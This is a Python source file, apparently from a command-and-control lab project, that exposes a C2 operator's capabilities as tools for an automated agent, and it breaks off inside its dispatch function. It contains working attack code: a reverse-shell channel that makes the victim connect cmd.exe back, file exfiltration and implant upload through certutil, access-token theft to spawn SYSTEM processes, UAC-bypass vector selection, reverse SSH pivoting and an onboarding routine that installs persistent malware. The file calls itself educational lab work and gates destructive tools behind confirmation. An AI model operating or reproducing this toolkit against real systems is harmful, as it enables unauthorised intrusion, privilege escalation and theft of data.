"""
agent_tools.py — machine-friendly tool layer over client.py's C2Client.

This is the agent's "hands": every operator capability in client.py is
exposed as a named tool with a JSON-schema, callable programmatically
(import + run_tool) or standalone (CLI / JSON-lines REPL so state such
as an open shell channel persists inside one process).

Design rules:
  • No new capabilities: everything here maps 1:1 onto modules the C2
    server/agent already dispatch (activity, registry, ssh, rdp,
    notify, shell). `raw` is allowlisted. The `defender` module is
    deliberately NOT exposed.
  • Destructive tools (mutations on the target) refuse to run unless
    the caller passes confirm=True — the driver asks the human first.
  • Push events from the victim are captured into an events buffer
    instead of being pretty-printed, so the agent can read them.

Educational / lab use only.
"""

from __future__ import annotations

import argparse
import base64
import collections
import json
import os
import socket
import sys
import threading
import time
from typing import Any, Callable

# Shared transport: c2core/client.py at the repo root — single source of truth
# (formerly duplicated under agent/ and c2_server/). Bootstrap the repo root
# onto sys.path so the import works from any cwd.
_REPO_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
if _REPO_ROOT not in sys.path:
    sys.path.insert(0, _REPO_ROOT)
from c2core import client as c2

# ──────────────────────────────────────────────────────────────────────
# Connection singleton
# ──────────────────────────────────────────────────────────────────────

_session: c2.C2Client | None = None

EVENTS: collections.deque[dict] = collections.deque(maxlen=500)
_event_seq = 0
_event_lock = threading.Lock()


def _capture_alert(data: dict) -> None:
    """Replaces client.print_alert in agent mode: buffer events, no ANSI."""
    global _event_seq
    with _event_lock:
        _event_seq += 1
        EVENTS.append({"seq": _event_seq, "received_at": time.strftime("%H:%M:%S"), **data})


def _listener_info(port: int) -> str:
    """Best-effort identity of whatever owns the TCP port (for error reports)."""
    try:
        import subprocess
        out = subprocess.run(
            ["lsof", "-nP", f"-iTCP:{port}", "-sTCP:LISTEN", "-t"],
            capture_output=True, text=True, timeout=5).stdout.split()
        if not out:
            return ("nothing visible to lsof (NOTE: a server running under "
                    "sudo/root can be invisible here — confirm with: "
                    f"sudo lsof -nP -iTCP:{port} -sTCP:LISTEN)")
        pid = out[0]
        cmd = subprocess.run(["ps", "-p", pid, "-o", "command="],
                             capture_output=True, text=True, timeout=5).stdout.strip()
        return f"pid {pid}: {cmd or 'unknown command'}"
    except Exception as exc:
        return f"(could not inspect: {exc})"


def connect(host: str, port: int, token: str,
            use_tls: bool = False, ca_cert: str | None = None) -> dict:
    """Connect + operator-authenticate. Idempotent."""
    global _session
    if _session is not None:
        return {"status": "ok", "message": f"Already connected to {host}:{port}"}
    c2.print_alert = _capture_alert  # patch the module-global the receiver calls
    # Reachability probe first: client.py swallows socket errors into a plain
    # {"status":"error"} response, so an unreachable server would otherwise be
    # mislabelled as a rejected token below.
    try:
        probe = socket.create_connection((host, port), timeout=5)
        probe.close()
    except OSError as exc:
        raise ConnectionError(
            f"Cannot reach C2 server at {host}:{port} — nothing is listening "
            f"there ({exc}). Start c2_server/server.py (or tests/mock_c2_server.py "
            f"for the lab) BEFORE the agent.")
    s = c2.C2Client(host=host, port=port, token=token,
                    use_tls=use_tls, ca_cert=ca_cert)
    s.connect()
    resp = s.authenticate()
    if resp.get("status") != "ok":
        s.close()
        raise ConnectionError(
            f"Authentication failed — the server at {host}:{port} rejected the "
            f"token you presented (<masked>); it replied: {resp.get('message')!r}. "
            "Lab mock default token: 'labtoken' (pass --token labtoken). "
            "Target C2 server: its C2_AUTH_TOKEN (default 'changeme'). "
            f"Process currently owning port {port}: {_listener_info(port)}")
    _session = s
    return {"status": "ok", "message": f"Authenticated to {host}:{port}"}


def disconnect() -> None:
    global _session
    if _session:
        _session.close()
        _session = None


def _send(module: str, payload: dict) -> dict:
    if _session is None:
        raise RuntimeError("Not connected — call connect() first")
    return _session.send(module, payload)


# ──────────────────────────────────────────────────────────────────────
# Reverse-shell channel (client.py's `shell` made interactive-only;
# here the same primitive becomes a programmatic command channel)
# ──────────────────────────────────────────────────────────────────────

class ShellChannel:
    _MAX_BUF = 10_485_760  # 10 MB total buffer cap

    def __init__(self, sock: socket.socket, peer: tuple):
        self.sock = sock
        self.peer = peer
        self.buf: list[bytes] = []
        self._lock = threading.Lock()
        self._alive = True
        self._t = threading.Thread(target=self._reader, daemon=True, name="shell-reader")
        self._t.start()

    def _reader(self):
        while self._alive:
            try:
                data = self.sock.recv(4096)
                if not data:
                    break
                with self._lock:
                    self.buf.append(data)
                    while sum(len(b) for b in self.buf) > self._MAX_BUF and self.buf:
                        self.buf.pop(0)
            except OSError:
                break
        self._alive = False

    def snapshot(self) -> int:
        with self._lock:
            return sum(len(b) for b in self.buf)

    def read_from(self, pos: int) -> str:
        with self._lock:
            joined = b"".join(self.buf)
        return joined[pos:].decode("utf-8", errors="replace")

    def write(self, line: str):
        self.sock.sendall((line + "\r\n").encode("utf-8", errors="replace"))

    def close(self):
        self._alive = False
        try:
            self.sock.close()
        except OSError:
            pass


_shell: ShellChannel | None = None


# ──────────────────────────────────────────────────────────────────────
# Tool registry
# ──────────────────────────────────────────────────────────────────────

class Tool:
    def __init__(self, name: str, description: str, params: dict,
                 fn: Callable[..., dict], destructive: bool = False,
                 needs: str | None = None):
        self.name, self.description, self.params = name, description, params
        self.fn, self.destructive, self.needs = fn, destructive, needs


REGISTRY: dict[str, Tool] = {}


def tool(name: str, description: str, params: dict,
         destructive: bool = False, needs: str | None = None):
    def deco(fn):
        REGISTRY[name] = Tool(name, description, params, fn, destructive, needs)
        return fn
    return deco


# ── Activity / monitoring ────────────────────────────────────────────

@tool("sysinfo", "Target system stats: OS, CPU, memory, uptime, disks.", {})
def t_sysinfo():
    return _send("activity", {"action": "system_stats"})


@tool("processes", "List running processes; optional name filter.",
      {"name": "string, substring filter (optional)"})
def t_processes(name: str | None = None):
    p: dict[str, Any] = {"action": "processes"}
    if name:
        p["name"] = name
    return _send("activity", p)


@tool("top_cpu", "Top processes by CPU.", {"limit": "int, default 10"})
def t_top_cpu(limit: int = 10):
    return _send("activity", {"action": "top_cpu", "limit": limit})


@tool("top_mem", "Top processes by memory.", {"limit": "int, default 10"})
def t_top_mem(limit: int = 10):
    return _send("activity", {"action": "top_mem", "limit": limit})


@tool("network", "Active network connections on the target.", {})
def t_network():
    return _send("activity", {"action": "network_connections"})


@tool("monitor_start", "Start the on-target snapshot monitor.",
      {"interval": "int seconds, default 5"})
def t_monitor_start(interval: int = 5):
    return _send("activity", {"action": "start_monitor", "interval": interval})


@tool("monitor_stop", "Stop the snapshot monitor.", {})
def t_monitor_stop():
    return _send("activity", {"action": "stop_monitor"})


@tool("monitor_get", "Return recent monitor snapshots.",
      {"limit": "int, default 5"})
def t_monitor_get(limit: int = 5):
    return _send("activity", {"action": "get_snapshots", "limit": limit})


# ── Registry ─────────────────────────────────────────────────────────

@tool("reg_list_keys", "List sub-keys under a registry key.",
      {"hive": "string, e.g. HKCU / HKLM / HKU / HKCC", "key_path": "string, e.g. Software\\Microsoft"})
def t_reg_keys(hive: str, key_path: str):
    return _send("registry", {"action": "list_keys", "hive": hive, "key_path": key_path})


@tool("reg_list_values", "List values under a registry key.",
      {"hive": "string", "key_path": "string"})
def t_reg_values(hive: str, key_path: str):
    return _send("registry", {"action": "list_values", "hive": hive, "key_path": key_path})


@tool("reg_read", "Read one registry value.",
      {"hive": "string", "key_path": "string", "value_name": "string (use '' for default)"})
def t_reg_read(hive: str, key_path: str, value_name: str = ""):
    return _send("registry", {"action": "read_value", "hive": hive,
                              "key_path": key_path, "value_name": value_name})


@tool("reg_write", "Create/overwrite a registry value. MUTATES THE TARGET.",
      {"hive": "string", "key_path": "string", "value_name": "string",
       "value_data": "string", "value_type": "string, REG_SZ|REG_DWORD|... (default REG_SZ)"},
      destructive=True)
def t_reg_write(hive: str, key_path: str, value_name: str, value_data: str,
                value_type: str = "REG_SZ"):
    return _send("registry", {"action": "write_value", "hive": hive, "key_path": key_path,
                              "value_name": value_name, "value_data": value_data,
                              "value_type": value_type})


@tool("reg_delete_value", "Delete a registry value. MUTATES THE TARGET.",
      {"hive": "string", "key_path": "string", "value_name": "string"}, destructive=True)
def t_reg_del_value(hive: str, key_path: str, value_name: str):
    return _send("registry", {"action": "delete_value", "hive": hive,
                              "key_path": key_path, "value_name": value_name})


@tool("reg_create_key", "Create a registry key. MUTATES THE TARGET.",
      {"hive": "string", "key_path": "string"}, destructive=True)
def t_reg_create_key(hive: str, key_path: str):
    return _send("registry", {"action": "create_key", "hive": hive, "key_path": key_path})


@tool("reg_delete_key", "Delete a registry key. MUTATES THE TARGET.",
      {"hive": "string", "key_path": "string"}, destructive=True)
def t_reg_delete_key(hive: str, key_path: str):
    return _send("registry", {"action": "delete_key", "hive": hive, "key_path": key_path})


# ── SSH ──────────────────────────────────────────────────────────────

@tool("ssh_connect", "Open an SSH session from the target. "
      "session_id defaults to host:port.",
      {"host": "string", "username": "string", "port": "int, default 22",
       "password": "string (optional — key-based if omitted)",
       "session_id": "string (optional)"})
def t_ssh_connect(host: str, username: str, port: int = 22,
                  password: str | None = None, session_id: str | None = None):
    p: dict[str, Any] = {"action": "connect", "host": host, "port": port,
                         "username": username,
                         "session_id": session_id or f"{host}:{port}"}
    if password:
        p["password"] = password
    return _send("ssh", p)


@tool("ssh_exec", "Run a command over an open SSH session.",
      {"session_id": "string", "command": "string"})
def t_ssh_exec(session_id: str, command: str):
    return _send("ssh", {"action": "exec", "session_id": session_id, "command": command})


@tool("ssh_list", "List open SSH sessions.", {})
def t_ssh_list():
    return _send("ssh", {"action": "list"})


@tool("ssh_disconnect", "Close an SSH session.", {"session_id": "string"})
def t_ssh_disconnect(session_id: str):
    return _send("ssh", {"action": "disconnect", "session_id": session_id})


# ── Pivot (reverse SSH tunnels through the victim) ────────────────

@tool("pivot_open", "Open a reverse SSH tunnel through the victim to reach an internal host. CHANGES TARGET STATE.",
      {"host": "string, internal target host", "port": "int, internal target port",
       "username": "string, SSH user for the tunnel", "password": "string (optional)",
       "session_id": "string (optional)"},
      destructive=True)
def t_pivot_open(host: str, port: int, username: str, password: str = "",
                 session_id: str | None = None):
    p: dict[str, Any] = {"action": "open", "host": host, "port": port,
                         "username": username, "password": password,
                         "session_id": session_id or f"{host}:{port}"}
    return _send("pivot", p)


@tool("pivot_stop", "Stop a reverse SSH tunnel.", {"session_id": "string"},
      destructive=True)
def t_pivot_stop(session_id: str):
    return _send("pivot", {"action": "stop", "session_id": session_id})


@tool("pivot_list", "List active reverse SSH tunnels through the victim.", {})
def t_pivot_list():
    return _send("pivot", {"action": "list"})


# ── RDP ──────────────────────────────────────────────────────────────

@tool("rdp_probe", "Check whether an RDP port is open on a host.",
      {"host": "string", "port": "int, default 3389"})
def t_rdp_probe(host: str, port: int = 3389):
    return _send("rdp", {"action": "probe", "host": host, "port": port})


@tool("rdp_open", "Open an RDP session from the target (spawns mstsc view).",
      {"host": "string", "username": "string", "port": "int, default 3389",
       "password": "string, default empty"})
def t_rdp_open(host: str, username: str, port: int = 3389, password: str = ""):
    return _send("rdp", {"action": "open", "host": host, "port": port,
                         "username": username, "password": password,
                         "session_id": f"rdp-{host}:{port}"})


@tool("rdp_list", "List RDP sessions on the target.", {})
def t_rdp_list():
    return _send("rdp", {"action": "list"})


@tool("rdp_close", "Close an RDP session.", {"session_id": "string"})
def t_rdp_close(session_id: str):
    return _send("rdp", {"action": "close", "session_id": session_id})


# ── Notifications ────────────────────────────────────────────────────

@tool("notify_start", "Start intercepting the victim's system notifications (push events).", {})
def t_notify_start():
    return _send("notify", {"action": "start"})


@tool("notify_stop", "Stop the notification monitor.", {})
def t_notify_stop():
    return _send("notify", {"action": "stop"})


@tool("notify_status", "Check notification monitor state.", {})
def t_notify_status():
    return _send("notify", {"action": "status"})


@tool("notify_popup", "Show a MessageBox popup on the victim's screen.",
      {"title": "string", "body": "string", "type": "info|warning|error, default info"})
def t_notify_popup(title: str, body: str, type: str = "info"):
    return _send("notify", {"action": "send_popup", "title": title, "body": body, "type": type})


@tool("notify_balloon", "Show a tray balloon tip on the victim.",
      {"title": "string", "body": "string",
       "type": "info|warning|error, default info", "timeout_ms": "int, default 6000"})
def t_notify_balloon(title: str, body: str, type: str = "info", timeout_ms: int = 6000):
    return _send("notify", {"action": "send_balloon", "title": title, "body": body,
                            "type": type, "timeout_ms": timeout_ms})


@tool("events", "Read push events buffered from the victim since a given seq (default: drain all).",
      {"since_seq": "int, default 0", "drain": "bool, default true"})
def t_events(since_seq: int = 0, drain: bool = True):
    with _event_lock:
        out = [e for e in EVENTS if e["seq"] > since_seq]
        if drain:
            EVENTS.clear()
    return {"status": "ok", "events": out}


# ── Shell channel + file operations ──────────────────────────────────

@tool("shell_open", "Open the reverse-shell channel: binds a local listener, "
      "makes the target connect a cmd.exe back, keeps it open for shell_exec. "
      "CHANGES TARGET STATE (spawns a process).",
      {"lhost": "string, IP the target must reach back at", "lport": "int, default 4445",
       "shell": "cmd.exe|powershell.exe, default cmd.exe", "wait_s": "int, accept timeout, default 30"},
      destructive=True, needs="none")
def t_shell_open(lhost: str, lport: int = 4445, shell: str = "cmd.exe", wait_s: int = 30):
    global _shell
    if _shell is not None:
        return {"status": "error", "message": "A shell channel is already open — use shell_exec or shell_close"}
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        srv.bind(("0.0.0.0", lport))
    except OSError as exc:
        return {"status": "error", "message": f"Cannot bind 0.0.0.0:{lport} — {exc}"}
    srv.listen(1)
    srv.settimeout(wait_s)
    resp = _send("shell", {"action": "start", "lhost": lhost, "lport": lport, "shell": shell})
    if resp.get("status") != "ok":
        srv.close()
        return resp
    try:
        sock, peer = srv.accept()
    except socket.timeout:
        srv.close()
        return {"status": "error", "message": f"Timed out after {wait_s}s waiting for the target to connect back"}
    finally:
        srv.close()
    _shell = ShellChannel(sock, peer)
    time.sleep(0.5)
    banner = _shell.read_from(0)
    return {"status": "ok", "connected_from": f"{peer[0]}:{peer[1]}",
            "banner": banner[:500], "message": "Shell channel open — use shell_exec for commands"}


@tool("shell_exec", "Run one command on the target through the open shell channel "
      "and return its output (waits for output to settle).",
      {"command": "string", "settle_s": "float, idle seconds before returning, default 1.5",
       "max_s": "float, hard cap, default 15"},
      needs="shell")
def t_shell_exec(command: str, settle_s: float = 1.5, max_s: float = 15):
    if _shell is None:
        return {"status": "error", "message": "No shell channel — call shell_open first"}
    pos = _shell.snapshot()
    _shell.write(command)
    deadline = time.time() + max_s
    last = -1
    last_change = time.time()
    while time.time() < deadline:
        cur = _shell.snapshot()
        if cur != last:
            last, last_change = cur, time.time()
        elif cur > pos and time.time() - last_change >= settle_s:
            break
        time.sleep(0.15)
    out = _shell.read_from(pos)
    return {"status": "ok", "command": command, "output": out}


@tool("shell_close", "Close the local side of the shell channel (the shell process on the target may persist — kill it with shell_kill).",
      {}, needs="shell")
def t_shell_close():
    global _shell
    if _shell is None:
        return {"status": "error", "message": "No shell channel open"}
    _shell.close()
    _shell = None
    return {"status": "ok", "message": "Shell channel closed"}


@tool("shell_kill", "Kill the shell process on the target (module-level stop). CHANGES TARGET STATE.",
      {}, destructive=True)
def t_shell_kill():
    r = _send("shell", {"action": "stop"})
    return r


@tool("shell_status", "Check whether a shell is running on the target.", {})
def t_shell_status():
    return _send("shell", {"action": "status"})


@tool("file_read", "Show a text file from the target (runs `type` over the shell channel).",
      {"path": "string, Windows path on the target, e.g. C:\\Users\\lab\\notes.txt"},
      needs="shell")
def t_file_read(path: str):
    return t_shell_exec(f'type "{path}"', settle_s=2.0)


@tool("dir_list", "List a directory on the target (runs `dir` over the shell channel).",
      {"path": "string, Windows path on the target"}, needs="shell")
def t_dir_list(path: str):
    return t_shell_exec(f'dir "{path}"', settle_s=2.0)


@tool("file_send", "Send a LOCAL text file to the target: base64-chunked through the "
      "shell channel and decoded with certutil. WRITES TO THE TARGET.",
      {"local_path": "string, path on the operator machine",
       "remote_path": "string, path on the target",
       "chunk_chars": "int, base64 bytes per echo line, default 700"},
      destructive=True, needs="shell")
def t_file_send(local_path: str, remote_path: str, chunk_chars: int = 700):
    try:
        with open(local_path, "rb") as fh:
            data = fh.read()
    except OSError as exc:
        return {"status": "error", "message": f"Cannot read local file — {exc}"}
    b64 = base64.b64encode(data).decode()
    tmp = f"{remote_path}.b64.tmp"
    # fresh start for the b64 carrier
    r = t_shell_exec(f'del /q "{tmp}" 2>nul', settle_s=0.8, max_s=5)
    for i in range(0, len(b64), chunk_chars):
        r = t_shell_exec(f'echo {b64[i:i+chunk_chars]}>> "{tmp}"', settle_s=0.8, max_s=10)
        if r.get("status") != "ok":
            return r
    r = t_shell_exec(f'certutil -decode "{tmp}" "{remote_path}" & del /q "{tmp}"',
                     settle_s=2.0, max_s=20)
    ok = ("successfully" in r.get("output", "").lower() or "completed" in r.get("output", "").lower()
          or r.get("status") == "ok")
    return {"status": "ok" if ok else "error",
            "local_bytes": len(data), "remote_path": remote_path,
            "output": r.get("output", "")}


@tool("file_download", "Download a file from the target to the operator machine via "
      "the shell channel (base64 + certutil encode).",
      {"remote_path": "string, path on the target",
       "local_path": "string, path on the operator machine"},
      needs="shell")
def t_file_download(remote_path: str, local_path: str):
    import base64 as b64mod
    tmp = f"{remote_path}.b64.tmp"
    r = t_shell_exec(f'certutil -encode "{remote_path}" "{tmp}"', settle_s=2.0, max_s=20)
    if "error" in r.get("output", "").lower() and r.get("status") != "ok":
        return {"status": "error", "message": f"certutil encode failed: {r.get('output', '')}"}
    r2 = t_shell_exec(f'type "{tmp}"', settle_s=2.0, max_s=15)
    t_shell_exec(f'del /q "{tmp}" 2>nul', settle_s=0.8, max_s=5)
    raw = r2.get("output", "")
    # Strip certutil headers/footers and the command echo
    lines = [l.strip() for l in raw.splitlines()
             if l.strip() and not l.strip().startswith("-----")
             and not l.strip().startswith("CertUtil")
             and ">" not in l and "type " not in l.lower()]
    try:
        decoded = b64mod.b64decode("".join(lines))
        with open(local_path, "wb") as fh:
            fh.write(decoded)
        return {"status": "ok", "remote_path": remote_path, "local_path": local_path,
                "bytes": len(decoded)}
    except Exception as exc:
        return {"status": "error", "message": f"decode/write failed: {exc}"}


# ── Token theft (T1134) — the ladder's TOP rung, elevated-agent only ──

@tool("token_posture", "Ask the agent what its CURRENT token can actually do: "
      "identity, elevation, whether SeDebugPrivilege / SeImpersonatePrivilege "
      "are held, and every process with its owner user — the donor-token map "
      "for T1134. SYSTEM donors (winlogon, services) only reachable once an "
      "elevation rung ran (UAC vector or T1078 runas).", {})
def t_token_posture():
    return {"whoami": _send("token", {"action": "whoami"}),
            "processes": _send("token", {"action": "list"})}


@tool("token_theft_demo", "Duplicate target pid's access token and briefly "
      "impersonate it to PROVE theft (auto-reverts unless persist). "
      "MITRE T1134. From a standard foothold this fails with an error naming "
      "the exact missing privilege — that refusal is the lesson, not a bug.",
      {"pid": "int, donor process (e.g. winlogon.exe pid from token_posture)",
       "persist": "bool, keep impersonation on the handler thread; default false"})
def t_token_theft_demo(pid: int, persist=False):
    keep = str(persist).lower() in ("1", "true", "yes")
    return _send("token", {"action": "steal", "pid": int(pid), "persist": keep})


@tool("token_spawn_as", "Create a process carrying the DONOR token "
      "(T1134.002 CreateProcessWithTokenW): steal winlogon/SYSTEM token -> "
      "spawn child as SYSTEM. Requires an elevated agent; refusal errors "
      "state which privilege is missing.",
      {"pid": "int, donor process", "cmd": "string, child command line"})
def t_token_spawn_as(pid: int, cmd: str):
    return _send("token", {"action": "spawn", "pid": int(pid), "cmd": str(cmd)})


# ── Raw (allowlisted) ────────────────────────────────────────────────

RAW_ALLOWED = {"ssh", "rdp", "registry", "activity", "notify", "shell",
               "pivot", "recon", "boot", "token", "cred"}


@tool("raw", "Send any module/action payload verbatim (allowlisted modules only).",
      {"module": f"string, one of {sorted(RAW_ALLOWED)}", "payload": "object with at least an 'action' key"})
def t_raw(module: str, payload: dict):
    if module not in RAW_ALLOWED:
        return {"status": "error",
                "message": f"Module {module!r} is not exposed by this wrapper. "
                           f"Allowed: {sorted(RAW_ALLOWED)}"}
    return _send(module, payload)


# ── Recon / UAC-vector selection ─────────────────────────────────────

_recon_cache: dict = {"facts": None, "ts": 0.0}


@tool("recon_target", "Collect read-only target facts (OS build, UAC policy, "
      "token, session, vector binaries, foothold, Defender). No writes, no "
      "process spawns on the target.", {})
def t_recon_target():
    import time
    resp = _send("recon", {"action": "collect"})
    if isinstance(resp, dict) and resp.get("status") == "ok":
        _recon_cache["facts"] = resp
        _recon_cache["ts"] = time.monotonic()
    return resp


@tool("choose_uac_vector", "Rank the lab's UAC escalation vectors "
      "(ms-settings / slui / cmstp) from recon facts using the local decision "
      "matrix — returns regime, ranked options, top verdict. READ-ONLY "
      "advisory; no target traffic unless a fresh recon is needed.",
      {"refresh": "bool, default True: re-run recon_target when cached facts "
                  "are older than 5 min or absent",
       "facts": "optional: explicit recon JSON to assess instead of cache"})
def t_choose_uac_vector(refresh: bool = True, facts: dict | None = None):
    import time
    try:
        import uac_vector_matrix as _uvm
    except ImportError:  # imported as part of the agent package
        from agent import uac_vector_matrix as _uvm
    if facts is None:
        stale = (_recon_cache["facts"] is None
                 or (time.monotonic() - _recon_cache["ts"]) > 300)
        if stale and refresh:
            r = t_recon_target()
            if not (isinstance(r, dict) and r.get("status") == "ok"):
                return {"status": "error",
                        "message": "recon_target failed — no facts to assess",
                        "raw": r}
        facts = _recon_cache["facts"]
    if facts is None:
        return {"status": "error",
                "message": "no cached recon facts; call recon_target first "
                           "or pass facts= explicitly"}
    return _uvm.assess(facts)


@tool("victim_checkins", "List pending victim boot check-ins awaiting a vector "
      "decision (double-clicked collectors inside the decision window) AND "
      "the recent check-in history with each final decision (no facts; ask "
      "raw boot/history {facts:true} for full facts of a past check-in). "
      "Non-destructive — use when a victim_checkin event arrived or you "
      "joined mid-window.", {})
def t_victim_checkins():
    return _send("boot", {"action": "pending"})


@tool("victim_decision", "Answer a pending victim_checkin: choose the vector "
      "the victim's collector exe must install. The decision MUST reach the "
      "server inside the check-in window (default 20 s) — if nobody answers, "
      "the attacker-host matrix auto-decides (standard-user victims auto-get "
      "'standard', or 'runas' when a credential is registered). vector: "
      "cmstp|slui|ms_settings|direct|standard|runas|trial|none "
      "(trial = NO user-type checks: attempt every vector this click, "
      "silent→visible→user-rights fallback, receipt the one that VERIFIED — "
      "this is the server auto-default now; standard = user-rights foothold, "
      "no elevation; runas = T1078 "
      "secondary logon with a registered credential — the victim stays "
      "standard, the AGENT wakes as admin and auto-chains toward SYSTEM; "
      "none = abort install silently). Lead "
      "with choose_uac_vector's verdict unless the human overrides it. "
      "Installs persistence on the victim machine — destructive.",
      {"victim_id": "int (from the victim_checkin event)",
       "vector": "cmstp | slui | ms_settings | direct | standard | runas | trial | none | auto",
       "cred": "string, OPTIONAL credential label when vector=runas "
               "(see creds_list); omit to use the sole registered one"},
      destructive=True)
def t_victim_decision(victim_id: int, vector: str, cred: str = ""):
    p = {"action": "decide", "victim_id": victim_id, "vector": vector}
    if cred:
        p["cred"] = cred
    return _send("boot", p)


# ── CRED vault (attacker-host, memory-only) — unlocks vector=runas ────

@tool("creds_add", "Register an admin credential on the ATTACKER host (never "
      "sent anywhere except inside a runas decision frame; never on disk; "
      "passwords never echoed back). This is what lets a STANDARD victim "
      "elevate: T1078 valid accounts. Lab passwords only — the C2 channel "
      "is cleartext by course design.",
      {"label": "string, handle e.g. 'red-lab'", "user": "string",
       "password": "***", "domain": "string, optional (host or domain)"})
def t_creds_add(label: str, user: str, password: str, domain: str = ""):
    return _send("cred", {"action": "add", "label": label, "user": user,
                          "password": password, "domain": domain})


@tool("creds_list", "Registered credentials with secrets REDACTED (label, "
      "user, domain, sha-8 fingerprint).", {})
def t_creds_list():
    return _send("cred", {"action": "list"})


@tool("creds_delete", "Wipe a registered credential from the attacker-host "
      "vault (after the lab window ends — they live in memory only and die "
      "with the server anyway).", {"label": "string"})
def t_creds_delete(label: str):
    return _send("cred", {"action": "delete", "label": label})


def _local_standalone() -> str:
    """The onboard upload source: repo-root build output first, c2_server/
    copy as fallback. Never staged automatically (build scripts leave
    artifacts at root; copying is a human decision)."""
    root = os.path.abspath(os.path.join(os.path.dirname(__file__), os.pardir))
    for cand in (os.path.join(root, "standalone.exe"),
                 os.path.join(root, "c2_server", "standalone.exe")):
        if os.path.isfile(cand):
            return cand
    return os.path.join(root, "standalone.exe")   # error message names it


@tool("target_onboard", "Full connect-time recon loop with a transport ladder: "
      "reach_probe (no creds) -> pick ssh/winrm/wmi/smb (quietest-capable; "
      "psexec explicit-only, it is the 7045-noisy teacher example) -> upload "
      "standalone.exe (native, or pull-channel via certutil when shares are "
      "LTAP-gated) -> '/recon' victim facts BEFORE installing -> matrix ranks "
      "UAC vectors -> '/install vector=X' (silent vectors headless-capable; "
      "one-click refused in auto mode). INSTALLED SOFTWARE — destructive. Lab "
      "targets only.",
      {"host": "string", "username": "string", "password": "str, optional",
       "key_path": "str, optional (ssh only)",
       "transport": "auto | ssh | winrm | wmi | smb | psexec (default auto)",
       "vector": "auto | cmstp | slui | ms_settings (default auto = matrix verdict)",
       "remote_path": "optional override, default C:\\Users\\<username>\\standalone.exe"},
      destructive=True)
def t_target_onboard(host: str, username: str, password: str | None = None,
                     key_path: str | None = None, vector: str = "auto",
                     remote_path: str | None = None, transport: str = "auto"):
    import json as _json
    try:
        import uac_vector_matrix as _uvm
        import transports as _tr
    except ImportError:
        from agent import uac_vector_matrix as _uvm   # type: ignore
        from agent import transports as _tr           # type: ignore
    remote = remote_path or f"C:\\Users\\{username}\\standalone.exe"
    steps: dict = {}

    # step 0: credential-free reach probe — always run (telemetry even when
    # the transport is explicit; also the no-creds recon lesson itself)
    probe = _tr.reach_probe(host)
    steps["probe"] = {"open": [k for k, v in probe["open"].items() if v],
                      "hints": {k: v for k, v in probe["hints"].items()
                                if v},
                      "suggested": probe["transports"]}
    if transport in ("", "auto"):
        cands = [c for c in probe["transports"] if c != "psexec"]
        if not cands:
            return {"status": "error", "stage": "probe", "steps": steps,
                    "hint": "no reachable transport (host down or firewalled) "
                            "— use the console/RDP door or open a lab hole"}
    else:
        cands = [transport]

    # step 1: ladder — open + smoke each candidate, keep the first winner
    t = None
    used = ""
    errs: dict = {}
    for kind in cands:
        try:
            cand = _tr.open_transport(kind, host, username, password,
                                      key_path, send=_send)
            smoke = cand.run("whoami")
            if smoke.get("status") == "ok" and (smoke.get("stdout") or "").strip():
                t, used = cand, kind
                break
            errs[kind] = "smoke run() returned no output"
            cand.close()
        except Exception as e:
            errs[kind] = f"{type(e).__name__}: {str(e)[:160]}"
    if t is None:
        return {"status": "error", "stage": "connect", "steps": steps,
                "transport_errors": errs,
                "hint": "creds wrong / transport blocked? probe says "
                        f"{steps['probe']['open']}"}
    steps["transport_used"] = used
    if errs:
        steps["ladder_fell_through"] = errs

    try:
        # step 2: stage the implant (native put or pull-channel fallback)
        if not t.put(_local_standalone(), remote):
            return {"status": "error", "stage": "upload", "steps": steps,
                    "hint": "is standalone.exe built and current at repo root "
                            "(ATTACKER_IP=... bash build_standalone.sh)? "
                            "pull-channel also failed — check 8000-range "
                            "egress from target back to the operator box"}
        steps["upload"] = "ok"

        # step 3: victim facts BEFORE install
        rec = t.run(f'"{remote}" /recon', timeout=60)
        out = rec.get("stdout", "")
        i, j = out.find("{"), out.rfind("}")
        if i < 0 or j < 0:
            return {"status": "error", "stage": "recon",
                    "steps": {**steps, "raw": out[:400]}}
        facts = _json.loads(out[i:j + 1])
        matrix = _uvm.assess(facts)
        steps["matrix"] = {"regime": matrix.get("regime"),
                           "verdict": (matrix.get("verdict") or {}).get("vector"),
                           "options": [(o["vector"], o["score"])
                                       for o in matrix["options"]]}

        # step 4: choose + install
        chosen = vector
        if chosen in ("", "auto"):
            v = matrix.get("verdict")
            if not v:
                return {"status": "no_vector", "steps": steps,
                        "note": "matrix found no viable/headless vector — "
                                "install NOT run"}
            if v.get("human_required"):
                return {"status": "error", "steps": steps,
                        "note": f"top vector {v['vector']} needs a human at "
                                f"the console (one-click) — impossible over a "
                                f"headless transport; run the installer "
                                f"interactively or pass vector= explicitly"}
            chosen = v["vector"]
        elif chosen == "cmstp":
            steps["warning"] = ("cmstp headless usually fails unless "
                                "ConsentPromptBehaviorAdmin=0; explicit "
                                "request honoured")

        inst = t.run(f'"{remote}" /install vector={chosen}', timeout=90)
        steps["install"] = {"vector": chosen,
                            "exit_code": inst.get("exit_code"),
                            "stdout": (inst.get("stdout") or "")[-600:],
                            "stderr": (inst.get("stderr") or "")[:200]}
        ok = inst.get("exit_code") == 0 or "VERIFIED" in (inst.get("stdout") or "")
        return {"status": "ok" if ok else "partial",
                "transport_used": used, "steps": steps,
                "next": "watch the C2 log for the dial-back "
                        "(Authenticated … role=agent), then verify with "
                        "recon_target over C2"}
    finally:
        t.close()


@tool("reach_probe", "Credential-free connection recon over the lab LAN: TCP "
      "banners on 22/445/135/5985/5986/3389 -> which transports are possible + "
      "OS hints (OpenSSH_for_Windows banner) + RDP NLA posture. Runs before "
      "target_onboard; victim logs ~nothing. Non-destructive.",
      {"host": "string"}, destructive=False)
def t_reach_probe(host: str):
    try:
        import transports as _tr
    except ImportError:
        from agent import transports as _tr   # type: ignore
    return _tr.reach_probe(host)


# ──────────────────────────────────────────────────────────────────────
# Dispatch
# ──────────────────────────────────────────────────────────────────────

def tool_catalog() -> list[dict]:
    return [{"name": t.name, "description": t.description, "params": t.params,
             "destructive": t.destructive, "requires": t.needs or "nothing"}
            for t in REGISTRY.values()]


def run_tool(name: str, args: dict | None = None, *, confirm: bool = False) -> dict:
    """Single entry point the agent driver calls. Returns a JSON-safe dict."""
    args = dict(args or {})
    t = REGISTRY.get(name)
    if t is None:
        return {"status": "error", "message": f"Unknown tool {name!r}",
                "available": sorted(REGISTRY)}
